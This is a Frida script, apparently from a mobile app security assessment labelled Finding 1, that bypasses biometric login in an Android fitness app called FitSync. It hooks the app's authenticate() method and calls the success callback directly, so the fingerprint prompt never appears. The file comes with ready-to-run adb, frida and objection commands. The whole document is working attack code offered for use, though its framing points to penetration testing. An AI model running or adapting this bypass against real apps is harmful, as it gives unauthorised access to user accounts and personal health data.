/*
 * FitSync — Finding 1: Biometric bypass                                 [V-01]
 *
 * BiometricHelper.authenticate() gates login on a plain boolean callback with
 * NO CryptoObject. The success path just calls onSuccess(). So we intercept
 * authenticate() and invoke onSuccess() ourselves — the fingerprint prompt
 * never even has to appear.
 *
 * Run — ATTACH to the running app (on this device -f/spawn crashes FitSync).
 * Open FitSync to the login screen first, then:
 *   PID=$(adb shell pidof com.fitsync.app | tr -d '\r')
 *   frida -U -p "$PID" -l 01-biometric-bypass.js
 *   (then tap the "Use fingerprint" button in the app)
 *
 * One-command alternative in objection:
 *   objection -g com.fitsync.app explore
 *   > android ui biometric_bypass
 */
Java.perform(function () {
  var BiometricHelper = Java.use('com.fitsync.app.util.BiometricHelper');
  var Function0 = Java.use('kotlin.jvm.functions.Function0');

  BiometricHelper.authenticate.implementation = function (onSuccess, onFailure) {
    console.log('\n[biometric] authenticate() intercepted — no fingerprint required');
    console.log('[biometric] calling onSuccess() directly → straight to dashboard');
    Java.cast(onSuccess, Function0).invoke();
    // We never call the real authenticate(), so no prompt is shown at all.
  };

  console.log('[*] Biometric bypass armed. Tap "Use fingerprint" in FitSync.');
});
